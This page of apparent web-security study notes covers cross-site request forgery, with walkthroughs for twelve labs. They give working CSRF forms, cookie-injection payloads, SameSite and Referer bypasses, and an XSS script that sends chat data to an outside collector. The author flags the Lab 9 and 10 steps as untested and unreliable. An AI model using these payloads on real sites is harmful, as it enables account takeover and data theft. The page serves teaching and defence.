[Home](../README.md) / [Web security](README.md) / Browser attacks

# Cross-site request forgery (CSRF)

| Reference | Details |
|---|---|
| **Summary** | A malicious site causes an authenticated user's browser to submit an unwanted request. |
| **Impact** | Unauthorized changes to the victim's account or data. |
| **Typical severity** | Medium to High |
| **CWE** | [CWE-352](https://cwe.mitre.org/data/definitions/352.html) |
| **OWASP Top 10 (2025)** | A01 Broken Access Control |
| **Where to test** | Email and password changes, payments, account linking, cookie-based sessions |
| **Tools** | Burp Suite (CSRF PoC generator) |
| **Remediation** | Require an unpredictable CSRF token that is tied to the session. |
| **Practice** | 12 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Labs: no defences](#labs-no-defences) · [How the attack is delivered](#how-the-attack-is-delivered) · [Common defences](#common-defences) · [Labs: bypassing CSRF tokens](#labs-bypassing-csrf-tokens) · [SameSite cookies](#samesite-cookies) · [Labs: bypassing Referer checks](#labs-bypassing-referer-checks) · [Mitigation](#mitigation)

## Description

The browser adds cookies to requests automatically. In a CSRF attack, a malicious page makes the victim's browser send a request to a site where they are logged in, so the site treats it as a legitimate request.

## Impact

- Actions performed as the victim
- Changed email address, password or profile
- Unwanted payments or purchases
- Changed or deleted data
- Misuse of the victim's permissions
- Loss of trust
- Compliance and financial problems

## Labs: no defences

Select a lab to open its steps.

<details>
<summary><b>Lab 1: CSRF with no defences</b></summary>

**Goal:** Change the victim's email address.

**Method:** The request contains no unpredictable value, so any site can submit it.

**Steps**

1. Log in and change your email address.
2. Find the request in Burp. Right-click and choose **Engagement tools > Generate CSRF PoC** (Burp Professional), or write it by hand:

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="anything@web-security-academy.net">
</form>
<script>document.forms[0].submit();</script>
```

3. Test it on yourself, then use a different email address.
4. Put it on the exploit server and deliver it.

</details>

## How the attack is delivered

- A link in an email or message that leads to the attacker's page
- Content placed on a popular site, such as in a comment

## Common defences

| Defence | How it works |
|---|---|
| CSRF token | A secret, unpredictable value that must be sent with each sensitive request |
| SameSite cookies | The browser limits when cookies go with requests from other sites |
| Referer check | The app checks which page sent the request. Weaker than a token |

## Labs: bypassing CSRF tokens

A token is a secret word that travels with the form:

```http
POST /my-account/change-email HTTP/1.1
Host: normal-website.com
Content-Type: application/x-www-form-urlencoded

csrf=EXAMPLE-TOKEN&email=example@normal-website.com
```

In every lab, the goal is to change the victim's email address.

<details>
<summary><b>Lab 2: The check depends on the method</b></summary>

**Goal:** Change the victim's email address.

**Method:** The token is validated for `POST` but not for `GET`.

**Steps**

1. Send the email change request to Repeater and change the token. It is refused.
2. Choose **Change request method**. The `GET` version works without a valid token.
3. Create a CSRF page from the `GET` request and deliver it.

</details>

<details>
<summary><b>Lab 3: The check runs only if a token is present</b></summary>

**Goal:** Change the victim's email address.

**Method:** The token is validated only when it is present.

**Steps**

1. Change the token. The request fails.
2. Remove the whole `csrf` parameter, not just its value. The request works.
3. Create a page without the token and deliver it.

</details>

<details>
<summary><b>Lab 4: The token is not tied to the session</b></summary>

**Goal:** Change the victim's email address.

**Method:** The token is not tied to the user's session, so the attacker's own token is accepted.

**Steps**

1. Log in as `carlos`, start an email change, copy the token and **drop** the request.
2. Log in as `wiener` in a private window and use that token. It works.
3. Get a fresh token from your own account and deliver:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="FRESH-UNUSED-TOKEN">
</form>
<script>document.forms[0].submit();</script>
```

</details>

<details>
<summary><b>Lab 5: The token is tied to a different cookie</b></summary>

**Goal:** Change the victim's email address.

**Method:** The token is tied to a `csrfKey` cookie that is independent of the session and can be set by the attacker.

**Steps**

1. Copy the `csrfKey` cookie and the `csrf` token from your own account.
2. Use both in the other account's request. It works.
3. Notice that the search feature puts your text in a `Set-Cookie` header.
4. Use it to plant your cookie, then send the form:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="YOUR-TOKEN">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20SameSite=None" onerror="document.forms[0].submit()">
```

</details>

<details>
<summary><b>Lab 6: The token is only copied into a cookie</b></summary>

**Goal:** Change the victim's email address.

**Method:** The application only compares the cookie with the form value (double submit), so any matching pair is accepted.

**Steps**

1. Change both values to the same text. The request is accepted.
2. Plant a fake cookie through the search feature and deliver:

```html
<form action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="attacker@example.com">
  <input type="hidden" name="csrf" value="fake">
</form>
<img src="https://YOUR-LAB-ID.web-security-academy.net/?search=test%0d%0aSet-Cookie:%20csrf=fake%3b%20SameSite=None" onerror="document.forms[0].submit();">
```

</details>

## SameSite cookies

SameSite decides whether a cookie goes with a request that starts on another site. Chrome has used `Lax` by default since 2021.

### Site and origin

| Term | Includes | Example |
|---|---|---|
| Site | Scheme, main domain and one level before it | `https://` and `example.com`, including its subdomains |
| Origin | Exact scheme, host name and port | `https://app.example.com:443` |

`http://app.example.com` and `https://app.example.com` count as different sites in most browsers.

### The three levels

| Level | When the cookie is sent from another site |
|---|---|
| `Strict` | Never |
| `Lax` | Only for `GET` requests when the user opens the page, such as by clicking a link |
| `None` | Always. Also needs `Secure` |

```http
Set-Cookie: session=EXAMPLE; SameSite=Strict
Set-Cookie: trackingId=EXAMPLE; SameSite=None; Secure
```

- `Strict` is the safest, but links from other sites open the page logged out.
- `None` suits cookies made for use on other sites, such as tracking cookies.
- A session cookie with `None` is worth investigating.

<details>
<summary><b>Lab 7: Bypass Lax with method override</b></summary>

**Goal:** Change the victim's email address.

**Method:** `Lax` cookies are sent with top-level `GET` requests, and the framework accepts `_method` to override the method.

**Steps**

1. Log in and change your email address. The request has no token.
2. Look at the login response. No SameSite value is set, so Chrome uses `Lax`.
3. In Repeater, change the request to `GET`. The server allows only `POST`.
4. Add `&_method=POST`. The server accepts it:

```http
GET /my-account/change-email?email=foo%40web-security-academy.net&_method=POST HTTP/1.1
```

5. Deliver a page that opens this address:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email?email=pwned@web-security-academy.net&_method=POST";
</script>
```

</details>

<details>
<summary><b>Lab 8: Bypass Strict with an on-site redirect</b></summary>

**Goal:** Change the victim's email address.

**Method:** A client-side redirect creates a second, same-site request that includes the cookies.

**Steps**

1. Confirm that the email change has no token and works with `GET`.
2. Post a comment. The confirmation page redirects you using `postId`.
3. Change `postId` so that the redirect goes to the email change, and deliver:

```html
<script>
document.location = "https://YOUR-LAB-ID.web-security-academy.net/post/comment/confirmation?postId=1/../../my-account/change-email?email=pwned%40web-security-academy.net%26submit=1";
</script>
```

This doesn't work with server-side redirects, because the browser remembers that the request began on another site.

</details>

<details>
<summary><b>Lab 9: Bypass Strict through a sibling domain</b></summary>

**Goal:** Read the victim's chat history and log in as them.

**Method:** A sibling domain counts as same-site. XSS on that domain can open the WebSocket with the victim's cookies.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open the live chat. Its `GET /chat` handshake has no unpredictable token.
2. Look through the responses in Burp. A header reveals the sibling domain `cms-YOUR-LAB-ID.web-security-academy.net`.
3. Its login page repeats the username without encoding it. This gives you XSS, and it also works with `GET`.
4. Take this script and URL-encode all of it:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send("READY"); };
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

5. Deliver a page that sends it as the username:

```html
<script>
document.location = "https://cms-YOUR-LAB-ID.web-security-academy.net/login?username=URL-ENCODED-SCRIPT&password=anything";
</script>
```

6. Poll **Collaborator**. The chat contains a password. Log in with it.

</details>

<details>
<summary><b>Lab 10: Bypass Lax with a newly issued cookie</b></summary>

**Goal:** Change the victim's email address.

**Method:** Without a SameSite attribute, Chrome sends a new cookie with cross-site `POST` requests for two minutes, so the attack first forces a new cookie.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Log in through the social login. The session cookie has no SameSite value.
2. See that opening `/social-login` gives you a new cookie without asking for a password.
3. Browsers block pop-ups without a click, so this page waits for one:

```html
<form method="POST" action="https://YOUR-LAB-ID.web-security-academy.net/my-account/change-email">
  <input type="hidden" name="email" value="pwned@web-security-academy.net">
</form>
<p>Click anywhere on the page</p>
<script>
window.onclick = () => {
  window.open('https://YOUR-LAB-ID.web-security-academy.net/social-login');
  setTimeout(() => document.forms[0].submit(), 5000);
};
</script>
```

4. Deliver it.

</details>

## Labs: bypassing Referer checks

The `Referer` header says which page sent the request. The name is a historic misspelling. Pages can hide or change it, so it is a weak defence.

<details>
<summary><b>Lab 11: The check runs only if the header is present</b></summary>

**Goal:** Change the victim's email address.

**Method:** The `Referer` header is suppressed, and the application skips the check when it is absent.

**Steps**

1. Change the `Referer`. The request fails.
2. Remove the header completely. The request works.
3. Add this line to the head of your CSRF page and deliver it:

```html
<meta name="referrer" content="no-referrer">
```

</details>

<details>
<summary><b>Lab 12: The check can be fooled</b></summary>

**Goal:** Change the victim's email address.

**Method:** The application only checks that its domain appears within the header, so the domain is added to the attacker's URL.

| Weak check | Bypass |
|---|---|
| Starts with the site name | `http://vulnerable-website.com.attacker-website.com/csrf-attack` |
| Contains the site name | `http://attacker-website.com/csrf-attack?vulnerable-website.com` |

**Steps**

1. In Repeater, confirm that this is accepted:

```http
Referer: https://arbitrary-incorrect-domain.net?YOUR-LAB-ID.web-security-academy.net
```

2. In your page's script, put the site name in the address:

```javascript
history.pushState("", "", "/?YOUR-LAB-ID.web-security-academy.net")
```

3. On the exploit server, add this header so that the full address is sent:

```http
Referrer-Policy: unsafe-url
```

4. Deliver the page.

</details>

## Mitigation

- Use a CSRF token that is unpredictable, tied to the session and checked on every sensitive request.
- Set `SameSite=Lax` or `Strict` on session cookies.
- Never change data with `GET` requests.
- Ask for the password again before sensitive changes.

---

Previous: [Dangling markup injection](22-dangling-markup.md) | Next: [Clickjacking](24-clickjacking.md)
